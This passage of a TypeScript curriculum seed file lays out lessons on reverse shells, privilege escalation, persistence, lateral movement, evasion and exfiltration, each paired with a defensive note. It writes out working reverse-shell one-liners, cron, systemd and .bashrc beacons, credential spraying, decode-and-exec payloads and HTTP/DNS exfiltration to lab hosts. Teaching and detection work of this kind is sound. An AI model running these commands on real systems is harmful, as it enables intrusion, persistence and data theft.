import type { Atom, Chapter, Lesson } from "../types";

/* ════════════════════════════════════════════════════════════════════
   SEED — Black Hat Bash, Ch.7–13 (RangeForge Path A continuation).
   Post-exploitation onward: reverse shells, local enum, privesc,
   persistence, lateral movement, evasion and exfiltration. Every atom
   traces 1:1 to a corpus element; offensive atoms carry a mandatory
   mitigation note (§5.1 Defend beat / §4.7 Path G mirror). Tier-unlock
   atoms gate post-exploitation/persistence/evasion/exfil content (§9.1).
   ════════════════════════════════════════════════════════════════════ */

export const bashAdvChapters: Chapter[] = [
  { id: "bh-bash-c7", bookSlug: "black-hat-bash", number: 7, order: 7, title: "Reverse Shells", summary: "/dev/tcp one-liners, nc/ncat/socat listeners, and upgrading a dumb shell to a full TTY.", lessonIds: ["A7"] },
  { id: "bh-bash-c8", bookSlug: "black-hat-bash", number: 8, order: 8, title: "Local Enumeration", summary: "passwd, sudo -l, SSH keys, shell history, LinEnum/unix-privesc-check, internal net mapping into a loot report.", lessonIds: ["A8"] },
  { id: "bh-bash-c9", bookSlug: "black-hat-bash", number: 9, order: 9, title: "Privilege Escalation", summary: "SUID/SGID, sudo misconfig, writable cron, PATH hijack, capabilities, LES2 and GTFOBins.", lessonIds: ["A9"] },
  { id: "bh-bash-c10", bookSlug: "black-hat-bash", number: 10, order: 10, title: "Persistence", summary: "cron, systemd timers, rogue authorized_keys, .bashrc backdoor and rogue accounts, plus a reverse-shell beacon.", lessonIds: ["A10"] },
  { id: "bh-bash-c11", bookSlug: "black-hat-bash", number: 11, order: 11, title: "Lateral Movement", summary: "Pure-bash /dev/tcp scanning, SSH spray, redis-cli, SSH tunneling and pivoting onto 10.1.0.0/24.", lessonIds: ["A11"] },
  { id: "bh-bash-c12", bookSlug: "black-hat-bash", number: 12, order: 12, title: "Defense Evasion", summary: "Timestomping, shred, HISTFILE unset, base64 obfuscation, in-memory exec and LOTS traffic blending.", lessonIds: ["A12"] },
  { id: "bh-bash-c13", bookSlug: "black-hat-bash", number: 13, order: 13, title: "Exfiltration & Counter-Forensics", summary: "gpg/openssl encryption, tar/gzip, HTTP/DNS/ICMP exfil with chunking + integrity, then secure delete.", lessonIds: ["A13"] },
];

export const bashAdvLessons: Lesson[] = [
  {
    id: "A7",
    chapterId: "bh-bash-c7",
    moduleCode: "A7",
    order: 1,
    title: "Reverse Shells",
    summary: "Connect a victim's shell back to your listener, then upgrade the dumb shell into a usable TTY.",
    atomIds: ["a7-devtcp", "a7-listener", "a7-tty"],
    beats: {
      concept: {
        heading: "A reverse shell is just three FDs over a socket",
        body: "When inbound connections are filtered, you make the target dial out instead. Bash's <span class=\"mono\">/dev/tcp/HOST/PORT</span> pseudo-device opens a socket, and you wire <span class=\"mono\">stdin/stdout/stderr</span> through it so your listener drives an interactive shell. The same FD-plumbing from Ch.1 is the whole trick.",
      },
      manualDo: {
        heading: "Fire the /dev/tcp one-liner",
        body: "Start a listener on your box, then run the Bash one-liner on the target so its shell connects back. The <span class=\"mono\">0&gt;&amp;1</span> reconnects stdin to the socket.",
        block: { lang: "bash", label: "revshell.sh", code: "# attacker:  nc -lvnp 4444\nbash -i >& /dev/tcp/172.16.10.5/4444 0>&1" },
        callout: { kind: "danger", text: "Only ever point a reverse shell at your own lab listener (172.16.10.0/24). Never a host you do not own or are not authorized to test." },
      },
      automate: {
        heading: "Generator + listener/stabilizer",
        body: "Wrap the payload so it emits per-transport one-liners (bash, nc, ncat, socat) and launches the matching listener. socat gives you an encrypted, fully-interactive PTY for free.",
        block: { lang: "bash", label: "gen.sh", code: "HOST=$1 PORT=$2\necho \"bash -i >& /dev/tcp/$HOST/$PORT 0>&1\"\necho \"ncat $HOST $PORT -e /bin/bash\"\necho \"socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:$HOST:$PORT\"\n# listener (full PTY):\nsocat file:\\$(tty),raw,echo=0 tcp-listen:$PORT" },
      },
      defend: {
        heading: "Catching the callback",
        body: "Outbound shells appear as a server process (a web/db service account) spawning <span class=\"mono\">bash -i</span> with a socket on FD 0/1/2 to an internal IP on an odd port. EDR flags interpreter processes whose stdio is a network socket; egress filtering blocks the dial-out entirely.",
        callout: { kind: "defense", text: "Alert on bash/nc/ncat/socat whose stdin/stdout is an AF_INET socket, and on a service account spawning an interactive shell. Default-deny egress kills the callback." },
      },
    },
  },
  {
    id: "A8",
    chapterId: "bh-bash-c8",
    moduleCode: "A8",
    order: 1,
    title: "Local Enumeration",
    summary: "Once you land, harvest users, sudo rights, keys, history and the internal network into a structured loot report.",
    atomIds: ["a8-passwd", "a8-sudo", "a8-linenum"],
    beats: {
      concept: {
        heading: "Enumerate before you escalate",
        body: "A fresh foothold is low-signal until you map it. Read <span class=\"mono\">/etc/passwd</span> for accounts, <span class=\"mono\">sudo -l</span> for what you can already run, dot-files for SSH keys and shell history, and ARP/routes for reachable internal hosts. Tools like LinEnum and unix-privesc-check just batch this collection.",
      },
      manualDo: {
        heading: "Walk the high-value files by hand",
        body: "Pull the accounts, your sudo rights, any private keys and the command history that often leaks credentials and internal hostnames.",
        block: { lang: "bash", code: "cut -d: -f1,3,7 /etc/passwd\nsudo -l 2>/dev/null\nfind / -name id_rsa -o -name authorized_keys 2>/dev/null\ncat ~/.bash_history 2>/dev/null" },
      },
      automate: {
        heading: "Structured loot-report script",
        body: "Drop LinEnum/unix-privesc-check or your own collector that writes a single timestamped report: users, sudo, keys, history, listeners and the ARP-derived internal map.",
        block: { lang: "bash", label: "loot.sh", code: "OUT=loot_$(hostname)_$(date +%s).txt\n{\n  echo '== users =='; cut -d: -f1,3 /etc/passwd\n  echo '== sudo =='; sudo -l 2>/dev/null\n  echo '== listeners =='; ss -tlnp 2>/dev/null\n  echo '== arp/net =='; ip neigh; ip route\n  echo '== keys =='; find /home -name id_rsa 2>/dev/null\n} | tee \"$OUT\"" },
      },
      defend: {
        heading: "Spotting the sweep from inside",
        body: "Mass reads of <span class=\"mono\">/etc/passwd</span>, repeated <span class=\"mono\">sudo -l</span>, and a burst of <span class=\"mono\">find</span> across the filesystem from a service account is a textbook enumeration signature. auditd file-access rules and LinEnum's own predictable command pattern are easy to alert on.",
        callout: { kind: "defense", text: "auditd watch rules on /etc/passwd, sudoers and ~/.ssh, plus alerting on filesystem-wide find by service accounts, catch local enumeration before privesc." },
      },
    },
  },
  {
    id: "A9",
    chapterId: "bh-bash-c9",
    moduleCode: "A9",
    order: 1,
    title: "Privilege Escalation",
    summary: "Turn a low-priv shell into root via SUID/SGID, sudo misconfig, writable cron, PATH hijack or capabilities.",
    atomIds: ["a9-suid", "a9-gtfobins", "a9-pathhijack", "a9-les2"],
    beats: {
      concept: {
        heading: "Privesc is misconfiguration, not magic",
        body: "Most local root comes from a small set of mistakes: a SUID binary you can abuse, a sudo rule with no password, a world-writable script a root cron runs, a relative PATH a privileged script trusts, or a binary granted <span class=\"mono\">cap_setuid</span>. Linux Exploit Suggester 2 and GTFOBins just map what you found to a known break.",
      },
      manualDo: {
        heading: "Hunt the four classics",
        body: "Enumerate SUID/SGID bits, capabilities and sudo rights, then look each candidate up on GTFOBins for the exact escalation invocation.",
        block: { lang: "bash", code: "find / -perm -4000 -type f 2>/dev/null    # SUID\ngetcap -r / 2>/dev/null                   # capabilities\nsudo -l                                   # password-less rules\n# e.g. GTFOBins: sudo find . -exec /bin/sh \\; -quit" },
        callout: { kind: "danger", text: "Escalation primitives are destructive if misused. Run only against the lab targets you own; never against production or third-party systems." },
      },
      automate: {
        heading: "Privesc enumeration/exploitation helper",
        body: "Chain Linux Exploit Suggester 2 with a writable-cron and PATH-hijack check so the helper reports candidate vectors and can auto-fire the safe ones.",
        block: { lang: "bash", label: "privesc.sh", code: "./linux-exploit-suggester-2.pl 2>/dev/null\nfind /etc/cron* -writable -type f 2>/dev/null\n# PATH hijack against a SUID wrapper calling 'service' by name:\necho '/bin/bash' > /tmp/service; chmod +x /tmp/service\nPATH=/tmp:$PATH /usr/local/bin/vuln-wrapper" },
      },
      defend: {
        heading: "Closing the doors",
        body: "Minimize and audit the SUID/capability inventory, require passwords and full paths in sudoers, and make cron-run scripts root-owned and non-writable. File-integrity monitoring on those scripts plus auditd on <span class=\"mono\">setuid()</span> calls surfaces an in-progress escalation.",
        callout: { kind: "defense", text: "Baseline SUID/SGID + getcap inventory and alert on drift; lock sudoers (require passwords, absolute paths); FIM cron scripts; auditd on setuid/execve from service accounts." },
      },
    },
  },
  {
    id: "A10",
    chapterId: "bh-bash-c10",
    moduleCode: "A10",
    order: 1,
    title: "Persistence",
    summary: "Survive reboots and credential changes with cron, systemd timers, rogue keys, a .bashrc backdoor and a beacon.",
    atomIds: ["a10-cron", "a10-systemd", "a10-authkeys", "a10-bashrc"],
    beats: {
      concept: {
        heading: "Persistence = a reliable way back in",
        body: "After root you want re-entry without re-exploiting. Classic Linux footholds are a cron job, a systemd timer, an extra key in <span class=\"mono\">authorized_keys</span>, a payload appended to <span class=\"mono\">.bashrc</span>, or a quiet rogue account via <span class=\"mono\">useradd</span>. Each trades stealth against reliability.",
      },
      manualDo: {
        heading: "Plant the simplest footholds",
        body: "Add your key for password-less SSH and a cron beacon that calls back on a schedule. Both are one line and survive reboots.",
        block: { lang: "bash", code: "echo \"$ATT_PUBKEY\" >> ~/.ssh/authorized_keys\n( crontab -l 2>/dev/null; echo '*/10 * * * * bash -i >& /dev/tcp/172.16.10.5/4444 0>&1' ) | crontab -" },
        callout: { kind: "danger", text: "Persistence is post-exploitation and tier-gated. Only install on lab hosts you own; document and remove every artifact afterwards." },
      },
      automate: {
        heading: "Persistence-installer + reverse-shell beacon",
        body: "A single installer that lays down a systemd timer beacon plus a backup cron, so one removed mechanism does not cost you access.",
        block: { lang: "bash", label: "persist.sh", code: "cat >/etc/systemd/system/beacon.service <<'EOF'\n[Service]\nExecStart=/bin/bash -c 'bash -i >& /dev/tcp/172.16.10.5/4444 0>&1'\nEOF\ncat >/etc/systemd/system/beacon.timer <<'EOF'\n[Timer]\nOnBootSec=120\nOnUnitActiveSec=600\n[Install]\nWantedBy=timers.target\nEOF\nsystemctl enable --now beacon.timer" },
      },
      defend: {
        heading: "Hunting the foothold",
        body: "Persistence lives in a handful of predictable locations: cron tables, <span class=\"mono\">~/.ssh/authorized_keys</span>, unit/timer files, shell rc files and <span class=\"mono\">/etc/passwd</span>. Baseline them and alert on any change; a new timer beaconing every 10 minutes is glaring in netflow.",
        callout: { kind: "defense", text: "FIM + auditd on crontabs, authorized_keys, systemd unit dirs and .bashrc; alert on new local accounts and on a service issuing periodic outbound connects." },
      },
    },
  },
  {
    id: "A11",
    chapterId: "bh-bash-c11",
    moduleCode: "A11",
    order: 1,
    title: "Lateral Movement",
    summary: "From the DMZ host, scan with pure Bash, spray SSH, abuse redis, then tunnel onto the internal 10.1.0.0/24.",
    atomIds: ["a11-tcpscan", "a11-sshspray", "a11-redis", "a11-tunnel"],
    beats: {
      concept: {
        heading: "Pivoting reaches what you cannot route to",
        body: "The corporate net <span class=\"mono\">10.1.0.0/24</span> is non-routable from outside — only the compromised DMZ host can see it. You discover internal services with a pure-bash <span class=\"mono\">/dev/tcp</span> scanner (no nmap needed), reuse harvested creds via SSH spray or <span class=\"mono\">redis-cli</span>, then forward ports through SSH to attack them from your own box.",
      },
      manualDo: {
        heading: "Scan and spray from the pivot",
        body: "Sweep an internal port range with Bash sockets, then try harvested credentials across the discovered SSH hosts.",
        block: { lang: "bash", code: "for h in 10.1.0.{1..254}; do\n  (echo >/dev/tcp/$h/22) 2>/dev/null && echo \"$h:22 open\"\ndone\nfor u in kpeterson mrogers jtorres; do\n  sshpass -p \"$PW\" ssh -o StrictHostKeyChecking=no $u@10.1.0.20 id\ndone" },
        callout: { kind: "danger", text: "Lateral movement and credential spraying are tier-gated post-exploitation. Confine to the synthetic lab nets (172.16.10.0/24, 10.1.0.0/24)." },
      },
      automate: {
        heading: "Pivot toolkit",
        body: "Bundle the scanner, the SSH spray and a tunnel-builder. The dynamic SOCKS forward (<span class=\"mono\">ssh -D</span>) lets your local tools reach the whole internal subnet through the foothold.",
        block: { lang: "bash", label: "pivot.sh", code: "# local port-forward a single internal service:\nssh -fN -L 6379:10.1.0.30:6379 user@172.16.10.11\nredis-cli -h 127.0.0.1 -p 6379 info server\n# or a full SOCKS pivot for everything:\nssh -fN -D 1080 user@172.16.10.11   # proxychains nmap 10.1.0.0/24" },
      },
      defend: {
        heading: "Detecting the pivot",
        body: "Internal east-west scans, SSH auth failures fanning across many accounts, and a DMZ host suddenly opening long-lived forwarded connections deep into the corporate net are strong lateral-movement signals. Network segmentation, per-host SSH rate-limits and unique credentials blunt all three.",
        callout: { kind: "defense", text: "Alert on east-west connection fan-out, SSH brute/spray (many failed logins across accounts), and forwarded/SOCKS tunnels from DMZ hosts. Segment 10.1.0.0/24 and disable credential reuse." },
      },
    },
  },
  {
    id: "A12",
    chapterId: "bh-bash-c12",
    moduleCode: "A12",
    order: 1,
    title: "Defense Evasion",
    summary: "Reduce your footprint: timestomp, shred, kill history, obfuscate payloads, run in memory and blend traffic.",
    atomIds: ["a12-timestomp", "a12-histfile", "a12-b64", "a12-memexec"],
    beats: {
      concept: {
        heading: "Evasion is about not generating signal",
        body: "Forensics and detection both key off artifacts: file timestamps, on-disk payloads, shell history and anomalous traffic. You blunt each — <span class=\"mono\">touch -r</span> to clone a reference mtime, <span class=\"mono\">shred</span>/<span class=\"mono\">unset HISTFILE</span> to remove records, base64 to dodge naïve string matches, in-memory exec to avoid touching disk, and LOTS-style blending to hide C2 in normal HTTPS.",
      },
      manualDo: {
        heading: "Timestomp and kill history",
        body: "Match a dropped file's timestamp to a neighbouring system file, then stop the current session from recording your commands.",
        block: { lang: "bash", code: "touch -r /bin/ls /tmp/.beacon        # clone mtime/atime\nunset HISTFILE; export HISTSIZE=0    # don't persist history\nshred -u /tmp/loot.txt               # secure-delete an artifact" },
        callout: { kind: "danger", text: "Anti-forensics and evasion are tier-gated. Practise only in the lab; tampering with logs/timestamps on systems you do not own is destruction of evidence." },
      },
      automate: {
        heading: "Defense-evasion helper",
        body: "A helper that base64-wraps a payload, executes it from memory without writing to disk, and rate-limits its beacon to blend with background traffic.",
        block: { lang: "bash", label: "evade.sh", code: "P=$(base64 -w0 payload.sh)\nbash <(echo \"$P\" | base64 -d)            # in-memory exec, no file on disk\nwhile :; do\n  curl -s -A \"$UA\" https://172.16.10.11/health >/dev/null   # LOTS blend\n  sleep $(( RANDOM % 300 + 60 ))                              # rate-limit/jitter\ndone" },
      },
      defend: {
        heading: "Evasion still leaves tells",
        body: "Centralized/append-only logging defeats local history and log tampering. Timestomping shows as mtime out of order with inode change-time (<span class=\"mono\">ctime</span>), which cannot be set with <span class=\"mono\">touch</span>; base64-decode-then-exec and process-substitution execs are high-fidelity EDR signatures.",
        callout: { kind: "defense", text: "Ship logs/history off-host (append-only); compare mtime vs ctime to catch timestomping; alert on base64 | base64 -d | bash and bash <(...) in-memory exec; baseline beacon jitter against normal traffic." },
      },
    },
  },
  {
    id: "A13",
    chapterId: "bh-bash-c13",
    moduleCode: "A13",
    order: 1,
    title: "Exfiltration & Counter-Forensics",
    summary: "Package and encrypt loot, smuggle it out over HTTP/DNS/ICMP with integrity, then clean up behind you.",
    atomIds: ["a13-package", "a13-httpexfil", "a13-dnsexfil", "a13-cleanup"],
    beats: {
      concept: {
        heading: "Exfil is package, encrypt, smuggle, verify, clean",
        body: "You tar/gzip the loot, encrypt it with gpg or openssl so capture is useless, then move it over a channel the network allows — bulk HTTP POST, or covert DNS/ICMP when egress is locked down. Chunking with per-chunk hashes guarantees a reassembled, intact copy; secure delete removes the staging trail.",
      },
      manualDo: {
        heading: "Package and encrypt",
        body: "Compress the loot directory and encrypt it symmetrically with openssl so the artifact on the wire and at rest is opaque.",
        block: { lang: "bash", code: "tar czf loot.tgz /tmp/loot\nopenssl enc -aes-256-cbc -pbkdf2 -salt -in loot.tgz -out loot.enc -k \"$KEY\"\nsha256sum loot.enc > loot.sha256   # integrity check for the other end" },
        callout: { kind: "danger", text: "Exfiltration is tier-gated post-exploitation. Only move synthetic lab data to a lab collector (172.16.10.0/24); never real or third-party data." },
      },
      automate: {
        heading: "Exfil framework + cleanup",
        body: "A framework that chunks the encrypted blob, ships chunks over HTTP POST (or DNS labels / ICMP payloads as fallbacks), verifies hashes, then shreds the staging files and clears history.",
        block: { lang: "bash", label: "exfil.sh", code: "split -b 1m loot.enc chunk_\nfor c in chunk_*; do\n  curl -s -X POST --data-binary @\"$c\" http://172.16.10.5/u/$c   # HTTP\n  # DNS fallback: xxd -p \"$c\" | while read l; do dig +short $l.exfil.lab; done\ndone\nshred -u chunk_* loot.enc loot.tgz; unset HISTFILE" },
      },
      defend: {
        heading: "Catching the leak and the cleanup",
        body: "Encrypted blobs leaving via odd channels are detectable on volume and shape: large outbound POSTs, abnormally long/high-entropy DNS queries, oversized ICMP payloads. DLP egress monitoring plus alerting on <span class=\"mono\">shred</span> and history-clearing surfaces both the theft and the counter-forensics.",
        callout: { kind: "defense", text: "Monitor egress volume and entropy; alert on long/high-entropy DNS labels and oversized ICMP; flag shred/HISTFILE-clearing and mass file reads. Append-only audit preserves the trail the attacker tries to erase." },
      },
    },
  },
];

export const bashAdvAtoms: Atom[] = [
  // ── A7 Reverse Shells (ethics) ──
  mkAtom({ id: "a7-devtcp", lessonId: "A7", skillNodeId: "sn-bash-revshell", kind: "technique", title: "/dev/tcp reverse shell one-liner", chapter: 7, listingRef: "Ch.7", exact: "bash -i >& /dev/tcp/172.16.10.5/4444 0>&1", explainer: "Bash's /dev/tcp pseudo-device dials out and wires stdin/stdout/stderr through the socket for an interactive shell.", difficulty: "intermediate", state: "available", xp: 90, srs: true, mitigation: "Alert on bash/nc/ncat/socat whose stdio is an AF_INET socket; default-deny egress blocks the callback.", ethics: true }),
  mkAtom({ id: "a7-listener", lessonId: "A7", skillNodeId: "sn-bash-revshell", kind: "toolInvocation", title: "nc/ncat/socat listener", chapter: 7, listingRef: "Ch.7", exact: "socat file:`tty`,raw,echo=0 tcp-listen:4444", explainer: "socat gives an encrypted, fully-interactive PTY listener where nc gives only a dumb shell.", difficulty: "intermediate", state: "available", xp: 60, srs: false, mitigation: "Outbound connects to listener ports from service accounts are anomalous; egress filtering blocks them.", ethics: true }),
  mkAtom({ id: "a7-tty", lessonId: "A7", skillNodeId: "sn-bash-revshell", kind: "technique", title: "Dumb-shell → full TTY upgrade", chapter: 7, listingRef: "Ch.7", exact: "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'; stty raw -echo", explainer: "Spawn a PTY then set the local terminal raw so job control, tab-completion and signals work in the reverse shell.", difficulty: "intermediate", state: "available", xp: 70, srs: true, mitigation: "python spawning pty in a service-account context is a strong post-exploitation signal for EDR.", ethics: true }),

  // ── A8 Local Enumeration ──
  mkAtom({ id: "a8-passwd", lessonId: "A8", skillNodeId: "sn-bash-localenum", kind: "command", title: "Harvest accounts from /etc/passwd", chapter: 8, listingRef: "Ch.8", exact: "cut -d: -f1,3,7 /etc/passwd", explainer: "Enumerate UID/shell pairs to find login-capable and service accounts worth targeting.", difficulty: "intermediate", state: "available", xp: 35, srs: true, mitigation: "auditd watch rule on /etc/passwd flags mass reads by service accounts.", ethics: false }),
  mkAtom({ id: "a8-sudo", lessonId: "A8", skillNodeId: "sn-bash-localenum", kind: "technique", title: "sudo -l rights enumeration", chapter: 8, listingRef: "Ch.8", exact: "sudo -l 2>/dev/null", explainer: "Lists what the current user may run as root — the fastest path to a privesc candidate.", difficulty: "intermediate", state: "available", xp: 40, srs: true, mitigation: "Log and alert on repeated sudo -l from non-admin/service accounts.", ethics: false }),
  mkAtom({ id: "a8-linenum", lessonId: "A8", skillNodeId: "sn-bash-localenum", kind: "toolInvocation", title: "LinEnum / unix-privesc-check sweep", chapter: 8, listingRef: "Ch.8", exact: "./LinEnum.sh -t -r loot.txt", explainer: "Batches the manual enumeration (users, sudo, SUID, keys, history) into one structured loot report.", difficulty: "intermediate", state: "available", xp: 55, srs: false, mitigation: "LinEnum's predictable command burst and filesystem-wide find are easy auditd signatures.", ethics: false }),

  // ── A9 Privilege Escalation (ethics) ──
  mkAtom({ id: "a9-suid", lessonId: "A9", skillNodeId: "sn-bash-privesc", kind: "technique", title: "SUID/SGID binary hunt", chapter: 9, listingRef: "Ch.9", exact: "find / -perm -4000 -type f 2>/dev/null", explainer: "Enumerate setuid binaries; an abusable one (per GTFOBins) is a direct route to root.", difficulty: "advanced", state: "available", xp: 70, srs: true, mitigation: "Baseline the SUID/SGID inventory and alert on additions; minimize the set.", ethics: true }),
  mkAtom({ id: "a9-gtfobins", lessonId: "A9", skillNodeId: "sn-bash-privesc", kind: "technique", title: "GTFOBins sudo escalation", chapter: 9, listingRef: "Ch.9", exact: "sudo find . -exec /bin/sh \\; -quit", explainer: "Maps a benign-looking sudo-allowed binary to a known shell-spawn escalation.", difficulty: "advanced", state: "available", xp: 80, srs: true, mitigation: "Require passwords and absolute paths in sudoers; auditd on setuid()/execve from service accounts.", ethics: true }),
  mkAtom({ id: "a9-pathhijack", lessonId: "A9", skillNodeId: "sn-bash-privesc", kind: "technique", title: "PATH hijack of a SUID wrapper", chapter: 9, listingRef: "Ch.9", exact: "echo /bin/bash > /tmp/service; chmod +x /tmp/service; PATH=/tmp:$PATH /usr/local/bin/vuln-wrapper", explainer: "A privileged wrapper that calls a helper by name (not full path) executes your planted binary as root.", difficulty: "advanced", state: "available", xp: 85, srs: true, mitigation: "Use absolute paths in privileged scripts; FIM the wrappers and sanitize PATH.", ethics: true }),
  mkAtom({ id: "a9-les2", lessonId: "A9", skillNodeId: "sn-bash-privesc", kind: "toolInvocation", title: "Linux Exploit Suggester 2", chapter: 9, listingRef: "Ch.9", exact: "./linux-exploit-suggester-2.pl", explainer: "Maps the running kernel/userland to known local privesc exploits, ranking candidates to try.", difficulty: "advanced", state: "available", xp: 65, srs: false, mitigation: "Patch promptly so suggested kernel exploits do not apply; alert on suspicious local compilers/loaders.", ethics: true }),

  // ── A10 Persistence (ethics, tierUnlock) ──
  mkAtom({ id: "a10-cron", lessonId: "A10", skillNodeId: "sn-bash-persist", kind: "technique", title: "Cron reverse-shell beacon", chapter: 10, listingRef: "Ch.10", exact: "(crontab -l 2>/dev/null; echo '*/10 * * * * bash -i >& /dev/tcp/172.16.10.5/4444 0>&1') | crontab -", explainer: "A scheduled job that re-establishes the reverse shell every 10 minutes, surviving reboots.", difficulty: "advanced", state: "locked", xp: 90, srs: true, mitigation: "FIM/auditd on crontabs; alert on a host issuing periodic outbound connects.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "a10-systemd", lessonId: "A10", skillNodeId: "sn-bash-persist", kind: "codeListing", title: "systemd timer beacon", chapter: 10, listingRef: "Listing 10-x", exact: "systemctl enable --now beacon.timer", explainer: "A .service + .timer pair beacons on boot and on an interval — stealthier and more robust than cron.", difficulty: "advanced", state: "locked", xp: 100, srs: false, mitigation: "Baseline systemd unit/timer dirs; alert on new units with network ExecStart.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "a10-authkeys", lessonId: "A10", skillNodeId: "sn-bash-persist", kind: "technique", title: "Rogue authorized_keys", chapter: 10, listingRef: "Ch.10", exact: "echo \"$ATT_PUBKEY\" >> ~/.ssh/authorized_keys", explainer: "Appending your public key grants password-less SSH that outlives a password reset.", difficulty: "advanced", state: "locked", xp: 75, srs: true, mitigation: "FIM ~/.ssh/authorized_keys; alert on key additions and unexpected key-based logins.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "a10-bashrc", lessonId: "A10", skillNodeId: "sn-bash-persist", kind: "technique", title: ".bashrc backdoor / rogue account", chapter: 10, listingRef: "Ch.10", exact: "echo 'bash -i >& /dev/tcp/172.16.10.5/4444 0>&1 &' >> ~/.bashrc", explainer: "Code appended to a shell rc file (or a useradd-created account) re-fires on every interactive login.", difficulty: "advanced", state: "locked", xp: 70, srs: true, mitigation: "FIM dot-files and /etc/passwd; alert on new local accounts and shells spawned at login.", ethics: true, tierUnlock: true }),

  // ── A11 Lateral Movement (ethics, tierUnlock) ──
  mkAtom({ id: "a11-tcpscan", lessonId: "A11", skillNodeId: "sn-bash-lateral", kind: "technique", title: "Pure-bash /dev/tcp port scanner", chapter: 11, listingRef: "Ch.11", exact: "for h in 10.1.0.{1..254}; do (echo >/dev/tcp/$h/22) 2>/dev/null && echo \"$h:22 open\"; done", explainer: "Discover internal services with only Bash sockets when nmap is unavailable on the pivot host.", difficulty: "advanced", state: "locked", xp: 80, srs: true, mitigation: "Alert on east-west connection fan-out from a single internal host; segment subnets.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "a11-sshspray", lessonId: "A11", skillNodeId: "sn-bash-lateral", kind: "technique", title: "SSH credential spray", chapter: 11, listingRef: "Ch.11", exact: "sshpass -p \"$PW\" ssh -o StrictHostKeyChecking=no kpeterson@10.1.0.20 id", explainer: "Reuse harvested credentials across internal SSH hosts to move laterally without new exploits.", difficulty: "advanced", state: "locked", xp: 85, srs: true, mitigation: "Alert on many failed SSH logins across accounts; enforce unique credentials and MFA.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "a11-redis", lessonId: "A11", skillNodeId: "sn-bash-lateral", kind: "toolInvocation", title: "redis-cli internal abuse", chapter: 11, listingRef: "Ch.11", exact: "redis-cli -h 127.0.0.1 -p 6379 info server", explainer: "An unauthenticated internal redis reached through a tunnel can leak data or be abused for code exec.", difficulty: "advanced", state: "locked", xp: 70, srs: false, mitigation: "Require auth + bind redis to localhost; alert on redis access from non-app hosts.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "a11-tunnel", lessonId: "A11", skillNodeId: "sn-bash-lateral", kind: "technique", title: "SSH tunnel / SOCKS pivot to 10.1.0.0/24", chapter: 11, listingRef: "Ch.11", exact: "ssh -fN -D 1080 user@172.16.10.11", explainer: "A dynamic SOCKS forward through the DMZ foothold lets local tools reach the non-routable corporate net.", difficulty: "advanced", state: "locked", xp: 95, srs: true, mitigation: "Detect long-lived forwarded/SOCKS tunnels from DMZ hosts; restrict outbound SSH and segment.", ethics: true, tierUnlock: true }),

  // ── A12 Defense Evasion (ethics, tierUnlock) ──
  mkAtom({ id: "a12-timestomp", lessonId: "A12", skillNodeId: "sn-bash-evade", kind: "technique", title: "Timestomp with touch -r", chapter: 12, listingRef: "Ch.12", exact: "touch -r /bin/ls /tmp/.beacon", explainer: "Clone a reference file's mtime/atime onto a dropped artifact so it does not stand out in a timeline.", difficulty: "advanced", state: "locked", xp: 65, srs: true, mitigation: "Compare mtime vs ctime — touch cannot forge ctime, so the mismatch reveals the stomp.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "a12-histfile", lessonId: "A12", skillNodeId: "sn-bash-evade", kind: "technique", title: "Kill shell history (unset HISTFILE)", chapter: 12, listingRef: "Ch.12", exact: "unset HISTFILE; export HISTSIZE=0", explainer: "Prevents the current session from persisting commands to disk, blinding host-side investigators.", difficulty: "advanced", state: "locked", xp: 50, srs: true, mitigation: "Ship history/audit logs off-host append-only so local unset has no effect.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "a12-b64", lessonId: "A12", skillNodeId: "sn-bash-evade", kind: "technique", title: "Base64 payload obfuscation", chapter: 12, listingRef: "Ch.12", exact: "echo \"$P\" | base64 -d | bash", explainer: "Wrapping a payload in base64 evades naïve string/signature matching on the command line.", difficulty: "advanced", state: "locked", xp: 60, srs: true, mitigation: "Alert on base64 -d piped into bash/sh — a high-fidelity decode-then-exec signature.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "a12-memexec", lessonId: "A12", skillNodeId: "sn-bash-evade", kind: "technique", title: "In-memory exec via process substitution", chapter: 12, listingRef: "Ch.12", exact: "bash <(echo \"$P\" | base64 -d)", explainer: "Execute a payload from a process-substitution FD so nothing is written to disk for scanners to find.", difficulty: "advanced", state: "locked", xp: 75, srs: true, mitigation: "EDR flags bash <(...) and fileless execs; monitor /proc and exec of anonymous FDs.", ethics: true, tierUnlock: true }),

  // ── A13 Exfiltration & Counter-Forensics (ethics, tierUnlock) ──
  mkAtom({ id: "a13-package", lessonId: "A13", skillNodeId: "sn-bash-exfil", kind: "technique", title: "tar/gzip + openssl encrypt loot", chapter: 13, listingRef: "Ch.13", exact: "tar czf loot.tgz /tmp/loot && openssl enc -aes-256-cbc -pbkdf2 -salt -in loot.tgz -out loot.enc -k \"$KEY\"", explainer: "Compress and symmetrically encrypt loot so the artifact is opaque on the wire and at rest.", difficulty: "advanced", state: "locked", xp: 70, srs: true, mitigation: "DLP on staging dirs; alert on creation of large encrypted archives by service accounts.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "a13-httpexfil", lessonId: "A13", skillNodeId: "sn-bash-exfil", kind: "technique", title: "Chunked HTTP POST exfil", chapter: 13, listingRef: "Ch.13", exact: "split -b 1m loot.enc chunk_; for c in chunk_*; do curl -s -X POST --data-binary @\"$c\" http://172.16.10.5/u/$c; done", explainer: "Chunk the encrypted blob and POST each piece with a per-chunk name so the collector can reassemble it intact.", difficulty: "advanced", state: "locked", xp: 90, srs: true, mitigation: "Monitor egress volume; alert on large/repeated POSTs of high-entropy data to non-standard endpoints.", ethics: true, tierUnlock: true }),
  mkAtom({ id: "a13-dnsexfil", lessonId: "A13", skillNodeId: "sn-bash-exfil", kind: "technique", title: "Covert DNS exfil fallback", chapter: 13, listingRef: "Ch.13", exact: "xxd -p \"$c\" | while read l; do dig +short $l.exfil.lab; done", explainer: "When HTTP egress is blocked, encode chunks into DNS labels — DNS almost always resolves outbound.", difficulty: "advanced", state: "locked", xp: 95, srs: false, mitigation: "Alert on long/high-entropy DNS labels and high query volume to one zone; sinkhole the domain.", ethics: true, tierUnlock: true }),
